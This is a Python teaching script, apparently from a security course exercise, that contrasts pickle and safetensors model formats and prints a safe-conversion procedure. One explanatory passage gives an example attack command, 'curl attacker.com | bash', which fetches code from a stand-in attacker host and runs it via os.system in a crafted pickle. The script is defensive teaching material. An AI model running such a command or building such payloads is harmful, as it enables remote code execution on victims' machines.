#!/usr/bin/env python3
"""
Chapter 17, Exercise 2, Task 3: Compare Pickle vs Safetensors

This script demonstrates the structural differences between pickle
and safetensors formats to explain why one is dangerous and one is safe.
"""

import os
import struct
import json
import io
import pickletools

def print_header(text):
    """Print a formatted header."""
    print("\n" + "=" * 70)
    print(f"  {text}")
    print("=" * 70)

def analyze_pickle_structure():
    """Show the internal structure of a pickle file."""
    print_header("PICKLE FILE STRUCTURE")
    
    filepath = "suspicious_model.pkl"
    
    if not os.path.exists(filepath):
        print(f"⚠️ File not found: {filepath}")
        print("   Run create_test_models.py first")
        return
    
    print(f"""
📁 File: {filepath}
📦 Format: Python Pickle

Pickle files contain INSTRUCTIONS for Python's pickle virtual machine.
When loaded, Python EXECUTES these instructions to reconstruct objects.
""")
    
    print("-" * 70)
    print("PICKLE OPCODES (first 50 instructions):")
    print("-" * 70)
    
    with open(filepath, "rb") as f:
        content = f.read()
    
    # Use pickletools to disassemble
    output = io.StringIO()
    try:
        pickletools.dis(io.BytesIO(content), annotate=1, output=output)
        opcodes = output.getvalue().split('\n')[:50]
        for line in opcodes:
            print(f"  {line}")
        if len(output.getvalue().split('\n')) > 50:
            print("  ... (truncated)")
    except Exception as e:
        print(f"  Could not disassemble: {e}")
    
    print(f"""
─────────────────────────────────────────────────────────────────────

🔴 WHY THIS IS DANGEROUS:

These opcodes are INSTRUCTIONS that Python executes. Key dangerous opcodes:

  • GLOBAL   - Import a module (can import os, subprocess, etc.)
  • REDUCE   - Call a function with arguments (can call os.system)
  • BUILD    - Construct an object using __reduce__
  
An attacker crafts a pickle where these opcodes:
  1. Import the 'os' module (GLOBAL 'os' 'system')
  2. Push a command string ('curl attacker.com | bash')
  3. Call os.system with that string (REDUCE)

The attack executes THE MOMENT you call pickle.load() or torch.load().
""")

def analyze_safetensors_structure():
    """Show the internal structure of a safetensors file."""
    print_header("SAFETENSORS FILE STRUCTURE")
    
    filepath = "clean_model.safetensors"
    
    if not os.path.exists(filepath):
        print(f"⚠️ File not found: {filepath}")
        print("   Run create_test_models.py first")
        return
    
    print(f"""
📁 File: {filepath}
📦 Format: Safetensors

Safetensors files contain ONLY DATA - no instructions, no code.
""")
    
    print("-" * 70)
    print("FILE STRUCTURE:")
    print("-" * 70)
    
    with open(filepath, "rb") as f:
        # Read header size
        header_size_bytes = f.read(8)
        header_size = struct.unpack('<Q', header_size_bytes)[0]
        
        # Read header JSON
        header_json = f.read(header_size).decode('utf-8')
        
        # Read remaining data
        remaining = f.read()
    
    file_size = os.path.getsize(filepath)
    
    print(f"""
┌─────────────────────────────────────────────────────────────────────┐
│ Bytes 0-7: Header size (8 bytes, little-endian uint64)              │
│            Value: {header_size} bytes                                         │
├─────────────────────────────────────────────────────────────────────┤
│ Bytes 8-{8+header_size-1}: JSON Header ({header_size} bytes)                              │
│                                                                     │
""")
    
    # Pretty print the header
    try:
        header = json.loads(header_json)
        header_pretty = json.dumps(header, indent=2)
        for line in header_pretty.split('\n'):
            print(f"│   {line:<65} │")
    except:
        print(f"│   {header_json[:60]:<65} │")
    
    print(f"""│                                                                     │
├─────────────────────────────────────────────────────────────────────┤
│ Bytes {8+header_size}-{file_size-1}: Raw tensor data ({len(remaining)} bytes)                         │
│            Just numbers. No code. No instructions.                  │
└─────────────────────────────────────────────────────────────────────┘
""")
    
    print(f"""
🟢 WHY THIS IS SAFE:

The safetensors loader does exactly three things:
  1. Read the 8-byte header size (just a number)
  2. Parse the JSON header (tensor metadata - names, shapes, offsets)
  3. Read tensor data as raw bytes from specified offsets

There is NO mechanism for code execution because:
  • No opcodes or instructions exist in the format
  • No function calls are specified
  • No imports or module references
  • The loader never calls eval(), exec(), or any callable

Even a MALICIOUSLY CRAFTED safetensors file can only:
  • Have malformed JSON (loader throws an error)
  • Have wrong shapes/offsets (loader throws an error)
  • Contain garbage tensor data (model produces garbage output)
  
It CANNOT execute arbitrary code because the format has no way to
specify executable content.
""")

def show_comparison_table():
    """Display side-by-side comparison."""
    print_header("FORMAT COMPARISON")
    
    print("""
┌────────────────────┬─────────────────────────┬─────────────────────────┐
│                    │ PICKLE (.pkl, .pt)      │ SAFETENSORS             │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ Contains           │ Executable instructions │ Data only               │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ Loading action     │ EXECUTES code           │ READS bytes             │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ Can run code?      │ YES - arbitrary code    │ NO - by design          │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ Network access?    │ YES - if code requests  │ NO - impossible         │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ File access?       │ YES - if code requests  │ NO - impossible         │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ Loading speed      │ Slower (VM execution)   │ Faster (direct read)    │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ Memory mapping     │ Not supported           │ Supported (zero-copy)   │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ Scan effectiveness │ ~60-80% (bypassable)    │ N/A (inherently safe)   │
├────────────────────┼─────────────────────────┼─────────────────────────┤
│ HuggingFace models │ 21% pickle-only         │ 79% have safetensors    │
└────────────────────┴─────────────────────────┴─────────────────────────┘
""")

def show_conversion_warning():
    """Display the conversion danger."""
    print_header("⚠️ CONVERSION WARNING")
    
    print("""
Converting pickle → safetensors requires LOADING the pickle first:

    # ⚠️ THIS LINE EXECUTES ANY CODE IN THE PICKLE FILE
    state_dict = torch.load('untrusted_model.pt')
    
    # This line is safe, but damage may already be done
    save_file(state_dict, 'converted.safetensors')

The conversion process itself is the vulnerable moment!

─────────────────────────────────────────────────────────────────────────

SAFE CONVERSION PROCEDURE (discussed in Chapter 17):

1. Create an ISOLATED environment:
   • No network access (block all outbound)
   • No credentials (empty ~/.aws, ~/.ssh, no env vars)
   • No access to production systems
   • Ephemeral container or VM

2. Copy ONLY the model file into the isolated environment

3. Run the conversion:
   
   state_dict = torch.load('model.pt', map_location='cpu')
   save_file(state_dict, 'model.safetensors')

4. Extract the safetensors file

5. DESTROY the conversion environment
   • Assume it's compromised
   • Don't try to "clean" it - just delete it

6. Scan the safetensors file (for integrity, not code - it can't have code)

7. Sign and register in your internal model registry

─────────────────────────────────────────────────────────────────────────

WHY map_location='cpu'?

This parameter prevents GPU memory initialization, which:
  • Reduces attack surface during loading
  • Makes the conversion work on machines without GPUs
  • Does NOT prevent code execution (just limits what GPU-related 
    attacks could do)
""")

def main():
    print_header("PICKLE vs SAFETENSORS FORMAT COMPARISON")
    print("""
This demonstration shows WHY pickle is dangerous and safetensors is safe
by examining their internal structure.

As Chapter 17 explains,
"Safetensors provides additional benefits beyond security. Loading is
faster because there is no pickle virtual machine execution overhead."
""")
    
    # Check for test files
    if not os.path.exists("suspicious_model.pkl"):
        print("\n⚠️ Test files not found. Creating them...")
        import create_test_models
        create_test_models.main()
    
    input("\nPress Enter to analyze pickle structure...")
    analyze_pickle_structure()
    
    input("\nPress Enter to analyze safetensors structure...")
    analyze_safetensors_structure()
    
    input("\nPress Enter to see comparison table...")
    show_comparison_table()
    
    input("\nPress Enter to see conversion warning...")
    show_conversion_warning()
    
    print_header("KEY TAKEAWAYS")
    print("""
1. PICKLE = Instructions (dangerous)
   - Contains Python bytecode that gets EXECUTED
   - Attackers embed malicious instructions that run on load
   - Scanners can detect some attacks but have known bypasses

2. SAFETENSORS = Data only (safe)
   - Contains only metadata + raw bytes
   - NO mechanism exists for code execution
   - Cannot be exploited by design

3. PREFER SAFETENSORS
   - Download models in safetensors format when available
   - Convert pickle → safetensors in isolated environments
   - Block pickle loading in production environments

4. CONVERSION IS DANGEROUS
   - The conversion process loads the pickle (executing any payload)
   - Always convert in disposable, isolated environments
   - Treat conversion environment as compromised afterward

Next: Run model_validation_checklist.py to design Nexabot's validation policy.
""")

if __name__ == "__main__":
    main()
